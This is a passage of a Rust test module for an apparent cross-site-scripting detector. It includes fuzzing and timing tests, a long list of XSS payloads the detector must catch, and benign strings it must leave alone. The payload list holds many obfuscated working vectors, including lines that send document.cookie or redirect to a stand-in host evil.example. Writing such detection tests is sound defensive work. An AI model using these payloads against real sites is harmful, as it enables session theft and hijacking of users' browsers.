            b"\r",
            b"<a",
            b"</",
            b"<svg/",
            b"top.",
            b"this.",
            b"self.",
            b"window[",
            b"location.",
            b"href",
            b"cookie",
            b"]",
            b"^",
            b"?.(",
            b".call(",
            b"onbeforeinput",
            b"onclose",
            b"void(0)",
            b"<object>",
            b"<link",
            b">",
            b"new ",
            b"name",
            b"=",
            b"onxyz",
            b"onward",
            b"onsale",
            b"void(null)",
            b"void 0",
            b"//",
            b"&a=",
            b"da\tta",
            b"<x:script",
            b"2.8",
            b"1.2\"",
        ];
        let mut seed = 0x2545_f491_4f6c_dd1du64;
        let mut next = move || {
            seed ^= seed << 13;
            seed ^= seed >> 7;
            seed ^= seed << 17;
            seed
        };
        (0..count)
            .map(|_| {
                let length = next() % 9;
                (0..length)
                    .flat_map(|_| pieces[(next() % pieces.len() as u64) as usize].to_vec())
                    .collect()
            })
            .collect()
    }

    #[test]
    fn finds_what_it_found_before() {
        let (mut found, mut all) = (0, 0);
        for text in mixtures(1_000_000) {
            let now = direct(&text, true, true);
            assert_eq!(
                now,
                script_before(&text),
                "{:?}",
                String::from_utf8_lossy(&text)
            );
            found += usize::from(now);
            all += 1;
        }
        // Enough of both kinds for the comparison to mean something.
        assert!(found > 50_000 && all - found > 50_000, "{found} of {all}");
    }

    fn found(value: &str) -> bool {
        script(value.to_ascii_lowercase().as_bytes())
    }

    /// A value made of what handlers are looked for behind costs no more
    /// for it.
    #[test]
    fn many_handlers_are_read_once() {
        for value in [
            format!("{} {}", "<".repeat(32 * 1024), "/oncut=".repeat(4600)),
            format!("<a {}", "/oncut=".repeat(9000)),
            " oncut=".repeat(9000),
        ] {
            let start = std::time::Instant::now();
            script(value.as_bytes());
            assert!(start.elapsed() < std::time::Duration::from_millis(500));
        }
    }

    /// Nor a value made of links that are script and do nothing, each a
    /// comment to the end of the value, which was once read to its end
    /// behind every one of them. And what ends a comment is still found,
    /// wherever it stands.
    #[test]
    fn many_links_that_do_nothing_are_read_once() {
        for unit in [
            "javascript://",
            "javascript:;//",
            "vbscript: //x",
            "&#106;avascript://",
        ] {
            let value = unit.repeat(256 * 1024 / unit.len());
            let start = std::time::Instant::now();
            assert!(!script(value.as_bytes()), "{unit}");
            let took = start.elapsed();
            assert!(
                took < std::time::Duration::from_millis(500),
                "{unit}: {took:?}"
            );
        }
        let comments = "javascript://".repeat(1000);
        for (value, runs) in [
            (format!("{comments}\nalert(1)"), true),
            (format!("{comments}%0aalert(1)"), true),
            (format!("{comments}\u{2028}alert(1)"), true),
            (format!("{comments}&#8232;alert(1)"), true),
            (format!("javascript://x\nalert(1) {comments}"), true),
            (format!("{comments} x"), false),
            // What ends a line stands before the comment, not in it.
            ("50% off\njavascript://x".to_string(), false),
            ("a&#10;b javascript://".to_string(), false),
        ] {
            assert_eq!(
                script(value.as_bytes()),
                runs,
                "{}",
                &value[value.len() - 40..]
            );
        }
    }

    #[test]
    fn attacks_are_found() {
        let missed: Vec<&str> = [
            "<script>alert(1)</script>",
            "<SCRIPT SRC=//evil.example/x.js></SCRIPT>",
            "<script",
            "\"><script>alert(document.cookie)</script>",
            "</script><script>alert(1)</script>",
            "</textarea><img src=x onerror=alert(1)>",
            "</title>",
            "<img src=x onerror=alert(1)>",
            "<img/src=x/onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<svg/onload=alert(1)>",
            // What the stress test of 2026-12-14 found missed: events that
            // are not on the list, in a tag or with something to run.
            "<body onhelp=alert(1)>",
            "<img src=x oncontextlost=alert(1)>",
            "<form onformchange=alert(1)>",
            "<body onorientationchange=alert(1)>",
            "\" oncontextlost=alert(1) x=\"",
            "x onaccesskeynotfound=alert(1)>",
            "<div style=width:1px;filter:glow onfilterchange=alert(1)>x</div>",
            // A backtick for a quote, a link spelled across a tab, a
            // script named through a namespace.
            "<img src=`x`onerror=alert(1)>",
            "<a href=\"da\tta:text/html,x\">x</a>",
            "<a href=\"da&#9;ta:text/html,x\">x</a>",
            "<x:script xmlns:x=\"http://www.w3.org/1999/xhtml\" src=//evil.example/x.js />",
            "<svg:script>alert(1)</svg:script>",
            // A link that looks like one that does nothing.
            "javascript:void(0);alert(1)",
            "javascript:void(0),alert(1)",
            "javascript:void(0)&alert(1)",
            "javascript:void(0)&&alert(1)",
            "javascript:void(alert(1))",
            "javascript:void alert(1)",
            "javascript:1;alert(1)",
            "javascript:1.5+alert(1)",
            "javascript://\nalert(1)",
            "javascript://\u{2028}alert(1)",
            "javascript:;alert(1)",
            "javascript:void(0)<alert(1)",
            "javascript:\\u0061lert(1)",
            "javascript:'str1ng'.replace('1',alert)",
            "javascript:\"a\"+alert(1)",
            "javascript:''-alert(1)",
            "javascript:;'a'.replace('a',alert)",
            "javascript:void(0);\"a\".replace(\"a\",alert)",
            "javascript:'a' in alert(1)",
            "javascript:'<script>alert(1)</script>'",
            // A quote that is escaped ends no string.
            "javascript:'\\'x'.replace(/x/,alert)",
            "javascript:\"\\\"x\".replace(/x/,alert)",
            // A string is the page that the link shows: a tag in it runs,
            // however it is written, whatever the page cuts off after it.
            "javascript:'\\x3cscript\\x3ealert(1)\\x3c/script\\x3e\\'x'",
            "javascript:'\\x3cscript\\x3ealert(1)\\x3c/script\\x3e' x",
            "javascript:'\\x3cscript\\x3ealert(1)\\x3c/script\\x3e'\"",
            "javascript:'\\u003cscript\\u003ealert(1)\\u003c/script\\u003e'",
            "javascript:'%3cscript%3ealert(1)%3c/script%3e' x",
            "javascript:'&lt;script&gt;alert(1)&lt;/script&gt;' x",
            "javascript:','+alert(1)",
            "javascript:' title='-alert(1)",
            "javascript:''(alert(1))",
            "javascript:'a'`${alert(1)}`",
            "javascript:'a'\nalert(1)",
            // What the browser takes out of a link or decodes in it,
            // between the bytes that one decision reads.
            "javascript:\\\tu0061lert(1)",
            "javascript:\\\nu0061lert(1)",
            "javascript:\\%750061lert(1)",
            "javascript:'a' i\tn alert(1)",
            "javascript:'a' i\nn alert(1)",
            "javascript:'a' instance\tof alert(1)",
            "javascript:'a' i%6e alert(1)",
            "javascript:void(0)&top=\t=alert(1)",
            "javascript:void(0)&top=\n=alert(1)",
            "javascript:1&top=\r=alert(1)",
            "javascript:void(0)&top=%3dalert(1)",
            "javascript:'a%27.replace(/a/,alert)",
            "javascript:'a&apos;.replace(/a/,alert)",
            "javascript:'a&#39;.replace(/a/,alert)",
            "javascript:'a%\t27.replace(/a/,alert)",
            "javascript:'a&percnt;27.replace(/a/,alert)",
            "javascript://&#8232;alert(1)",
            "javascript:void al\\u0065rt(1)",
            "javascript:1..\\u0063onstructor.constructor('alert(1)')()",
            "javascript:1.. \\u0063onstructor.constructor('alert(1)')()",
            "javascript:void(0)&quot;alert(1)",
            "javascript:void(0)&apos;alert(1)",
            "javascript:void(0)//&#x2029;alert(1)",
            "javascript://&#10;alert(1)",
            "javascript:'a' i&percnt;6e alert(1)",
            "javascript:\\&percnt;750061lert(1)",
            "javascript:void(0)&top=&equals;alert(1)",
            "javascript:'a&#37;27.replace(/a/,alert)",
            "javascript:'a' i&tab;n alert(1)",
            "javascript:\"a%\n22.replace(/a/,alert)",
            "javascript:'a%\r\t27.replace(/a/,alert)",
            "javascript:&quot;a&quot;.replace(&quot;a&quot;,alert)",
            "javascript:void(0)>alert(1)",
            "javascript:1<alert(1)",
            "javascript:void 0<alert(1)",
            "javascript:void(0)&lt;alert(1)",
            "<body onload = alert(1)>",
            "<a href=\"x\" onmouseover=\"alert(1)\">",
            "<details open ontoggle=alert(1)>",
            "<input autofocus onfocus=alert(1)>",
            "<iframe src=javascript:alert(1)>",
            "<object data=x>",
            "<embed src=x>",
            "<math><mi xlink:href=\"data:x,<script>alert(1)</script>\">",
            "<base href=//evil.example/>",
            "<meta http-equiv=refresh content=0;url=//evil.example>",
            "<link rel=import href=x>",
            "<style>@import 'x'</style>",
            // Out of an attribute.
            "\" onmouseover=\"alert(1)",
            "' onfocus='alert(1)' autofocus='",
            "x\" autofocus onfocus=alert(1) y=\"",
            "\"/onclick=alert(1)//",
            // A link that is script.
            "javascript:alert(1)",
            "JaVaScRiPt:alert(1)",
            "java\tscript:alert(1)",
            "javascript://%0aalert(1)",
            " javascript:alert(1)",
            "vbscript:msgbox(1)",
            "data:text/html,<b>x</b>",
            "data:text/html;base64,PHNjcmlwdD4=",
            // Out of a string in a script.
            "\";alert(1)//",
            "';alert(1);//",
            "'-alert(1)-'",
            "\"+alert(1)+\"",
            "');alert(1);//",
            "'-prompt`1`-'",
            "\";document.location='//evil.example/'+document.cookie//",
            "';window.location='//evil.example'//",
            "${alert(1)}",
            "`;fetch('//evil.example')//",
            // Spellings the review of 2026-11-22 found missed (C8).
            "\";\nalert(1)//",
            "\"\nalert(1)//",
            "'\t-alert(1)-'",
            "javascript: alert(1)",
            "javascript:\n\tdocument.location='//evil.example'",
            "javascript: \talert(document.cookie)",
            "\"\nwindow.location='//evil.example'//",
            "\";\ndocument.location='//evil.example'//",
            "\"\nlocation='//evil.example'//",
            "javascript: location.href = '//evil.example'",
            "javascript:\n\tdocument.write(atob('x'))",
            "\"\nlocation.assign('//evil.example')",
            "\"\nparent.location='//evil.example'",
            "\"\nwindow.top.location = '//evil.example'",
            "\"\nwindow.location.assign('//evil.example')",
            // What the review of 2026-12-07 found missed.
            // The name of a link spelled with character references.
            "<a href=\"&#106;avascript:alert(1)\">x</a>",
            "<a href=\"&#x6a;avascript:alert(1)\">x</a>",
            "<a href=\"&#x6A;avascript:alert(1)\">x</a>",
            "<a href=\"&#0000106avascript:alert(1)\">x</a>",
            "<a href=\"javascript&colon;alert(1)\">x</a>",
            "<a href=\"java&Tab;script:alert(1)\">x</a>",
            "<a href=\"java&NewLine;script&#58;alert(1)\">x</a>",
            "<form action=\"&#106;avascript:alert(1)\">",
            "<a href=\"&#100;ata:text/html;base64,PHNjcmlwdD4=\">x</a>",
            "javascript&colon;alert(1)",
            // Handlers that were not on the list.
            "<div oncontentvisibilityautostatechange=alert(1) style=content-visibility:auto>",
            "<x onwebkitanimationend=alert(1)>",
            "<x onwebkittransitionend=alert(1)>",
            "\" onbeforeinput=alert(1) contenteditable \"",
            "<x onsecuritypolicyviolation=alert(1)>",
            "<button oncommand=alert(1)>",
            "<x ongesturestart=alert(1)>",
            "<x onfullscreenchange=alert(1)>",
            "<form onformdata=alert(1)>",
            "<body onunhandledrejection=alert(1)>",
            "<body onbeforeprint=alert(1) onafterprint=alert(1)>",
            "<x onbeforematch=alert(1) hidden=until-found>",
            "<dialog onclose=alert(1) oncancel=alert(1)>",
            "<video onratechange=alert(1) oncanplay=alert(1)>",
            // Out of a string in a script, the call not written bare.
            "'-top.alert(1)-'",
            "';top.alert(1)//",
            "';window['alert'](1)//",
            "'-alert?.(1)-'",
            "'-(alert)(1)-'",
            "'-alert.call(null,1)-'",
            "'-this.alert(1)-'",
            "'-parent.alert(1)-'",
            "'-new Function(name)()-'",
            "']);alert(1)//",
            "'];alert(1)//",
            "'}]);alert(1)//",
            "'^alert(1)^'",
            "'|alert(1)|'",
            "'?alert(1):'",
            // An attribute without quotes, which a space ends.
            "x onmouseover=alert(1)",
            // What the review found missed.
            "';window.onerror=alert;throw 1//",
            "';document.onclick=x//",
            "'<alert(1)<'",
            "'==alert(1)=='",
            "';window.addEventListener('load',x)//",
            "data:text&sol;html;base64,PHNjcmlwdD4=",
            "<a < onclick=x>",
            "<b>x</b><i onclick=x>",
            "';self['alert'](1)//",
            "'-self.alert(1)-'",
            "';window.name.x//",
            "&#0000000000000000000000000000000000000000106;avascript:alert(1)",
            "x onfocus=\"alert(1)\" autofocus",
            "1 onclick=top.alert(1)",
        ]
        .into_iter()
        .filter(|value| !found(value))
        .collect();
        assert_eq!(missed, [] as [&str; 0]);
    }

    #[test]
    fn ordinary_text_is_left_alone() {
        let flagged: Vec<&str> = [
            "",
            "hello world",
            "a < b",
            "a<b and c>d",
            "x <3 y",
            "1 << 4",
            "<3",
            "<>",
            "Vec<String>",
            "<b>bold</b>",
            "<img src=cat.png>",
            "<a href=https://example.com>link</a>",
            "<p class=\"note\">text</p>",
            "<scripted",
            "</div>",
            "O'Reilly",
            "it's on = off",
            // Attributes of other markup, and words, that begin with "on".
            "<product onsale=\"true\" onhand=\"5\">",
            "<stock onorder=3 onhold=1>",
            "the \"best\" onset=early",
            "x ontology=animals",
            "a on=b",
            "<b>x</b> only=1",
            "x onward=alert",
            "x onfoo=bar",
            "<x onxxx=1>",
            "<config onvalue=5 onstate=ready>",
            "<status onstandby=yes>",
            "<widget onmount=setup>",
            "<atom:link href=\"https://example.com/feed\" rel=\"self\"/>",
            "<dc:title>x</dc:title>",
            "<x:scripted>",
            "metadata:text/html",
            // Links that do nothing, as pages' own scripts report them.
            "{\"destination\":\"javascript:void(0)\",\"id\":\"\"}",
            "{\"destination\":\"javascript:void(0);\",\"id\":\"\"}",
            "{\"destination\":\"javascript:;\",\"id\":\"\"}",
            "{\"destination\":\"javascript:(void)\",\"id\":\"\"}",
            "{\"destination\":\"javascript:void(null);\",\"id\":\"\"}",
            "{\"destination\":\"javascript://\",\"id\":\"cart\"}",
            "{\"ai.internal.sdkVersion\":\"javascript:2.8.18\",\"ai.user.id\":\"k1\"}",
            "javascript:2.8.18",
            "javascript:void('0');&ot=a&s=1x1",
            "javascript:void(0)&ep.link_domain=example.com",
            "<a href=\"javascript:void(0)\">\n<span class=\"x\">more</span></a>",
            "javascript:void 0",
            "javascript:void(0);",
            "\"online=true\"",
            "\"a\" one=two",
            "he said \"only = this\"",
            "onerror=alert(1)",
            "turn on error=reporting",
            "JavaScript: The Good Parts",
            "javascript",
            "learn javascript: basics",
            "javascript: the good parts",
            "JavaScript: fetch() in depth",
            "JavaScript: document.querySelector vs getElementById",
            "const a = \"x\";\ndocument.title = a;",
            "\"Contract\"\nDocument.pdf is attached",
            "Skills:\nJavaScript:\nReact, Vue",
            "JavaScript:\nfetch() in depth",
            "JavaScript:\ndocument.querySelector vs getElementById",
            "\"Home\"\nlocation == here",
            "resource \"azurerm_resource_group\" \"rg\" {\n  name     = \"example\"\n  \
             location = \"West Europe\"\n}",
            "add_header X-Frame-Options \"DENY\";\nlocation = /50x.html {",
            "Name: \"Office\"\nLocation = Berlin",
            "def __init__(self, location):\n    self.title = \"Home\"\n    self.location = location",
            "Files: \"report\"\nDocument.final(2).pdf",
            "x = \"a\"\nself.save(data)",
            "JavaScript:\n- React\n- Vue",
            "Topics for JavaScript:\nClosures",
            "JavaScript:\tES6",
            "javascript: ",
            "he said \"\nhello\"",
            "lang=javascript:",
            "typescript:strict",
            "data:image/png;base64,iVBORw0KGgo=",
            "metadata:text/html",
            "he said \"alert (the team)\"",
            "\"alert\"",
            "'; drop table users;--",
            "' or 1=1--",
            "$5 {discount}",
            "${name}",
            "`code`",
            "time: 10:30",
            "https://example.com/a?b=c",
            "alert(1)",
            "document.cookie",
            "window.location",
            "don't alert(me)",
            // What the review of 2026-12-07 found struck.
            "javascript:void(0)",
            "javascript:void(0);",
            "javascript:;",
            // As a page's links are written in what a counter of clicks
            // sends: JSON in a field, once or twice escaped, or the tag.
            "{\"href\":\"javascript:;\",\"id\":1}",
            "{\"href\":\"javascript:\",\"text\":\"more\"}",
            "{\"href\":\"javascript:\"}",
            "{\"links\":[\"javascript:;\"],\"n\":2}",
            "{\\\"href\\\":\\\"javascript:;\\\",\\\"id\\\":1}",
            "{\"href\":\"javascript:void(0)\",\"id\":1}",
            "<a href=\"javascript:;\" class=\"more\">more</a>",
            "<a href='javascript:' id='y'>more</a>",
            "{\"href\":\"javascript:;\",\"@type\":\"link\"}",
            "{\"href\":\"javascript:\",\"@type\":\"link\"}",
            "{\"links\":[\"javascript:;\",\"#\"]}",
            "javascript:''",
            "javascript:\"\"",
            "javascript:;''",
            "{\\\"href\\\":\\\"javascript:void(0)\\\",\\\"id\\\":1}",
            "{\\\"v\\\":\\\"javascript:2.8.18\\\",\\\"id\\\":1}",
            "{&quot;href&quot;:&quot;javascript:void(0)&quot;,&quot;id&quot;:1}",
            "{&quot;href&quot;:&quot;javascript:void(0)&quot;}",
            "&lt;a href=&quot;javascript:void(0)&quot;&gt;more&lt;/a&gt;",
            "<a href=\"javascript:;\">terms &amp; conditions</a>",
            "<a href=\"javascript:;\">save 20%</a>",
            "{\"href\": \"javascript:;\",\n\t\"id\": 1}",
            "<a href=\"javascript:;\" width=\"100%\">x</a>",
            "close the \"settings\" window.",
            "\"final\" document.pdf",
            "git cat-file -p <object>",
            "use the <link> and <meta> tags",
            "${location.city}",
            // What the review found struck.
            "<p class=\"note\">fetch(url) returns a promise</p>",
            "{\"run\": function(e) {}}",
            "\"welcome\" document.onboarding.pdf",
            "the \"main\" window.once more",
            "a &#0; b: javascript",
            "List<String> onLoad = new ArrayList<>();",
            "a<b> onclick = c",
            "print(\"x\", self[0])",
            "self.load(\"weights\"); self.eval()",
            "{\"prompt\": self.prompt(text)}",
            "{\"name\": parent.name}",
            // And what the widening must leave alone.
            "tom &amp; jerry: the movie",
            "AT&T: javascript is required",
            "R&D &#8212; javascript: the basics",
            "a &#58; b",
            "set onerror=continue in the config",
            "use onclick=handler here",
            "turn onload = off",
            "print(\"total\", self.name)",
            "puts \"x\", this.title",
            "\"name\": top.secret",
            "\"a\"; the topic is open",
            "say \"hi\" (alert the team)",
            "\"rate\": confirmed",
            "\"q\" ? fetching : waiting",
            "it's online = true",
            "\"x\" oncology = department",
            "\"x\" onshore = yes",
            "\"x\" onset = early",
            "\"x\" onward = march",
            "the \"window[0]\" pane",
            "<objective>",
            "<linked>",
        ]
        .into_iter()
        .filter(|value| found(value))
        .collect();
        assert_eq!(flagged, [] as [&str; 0]);
    }
}
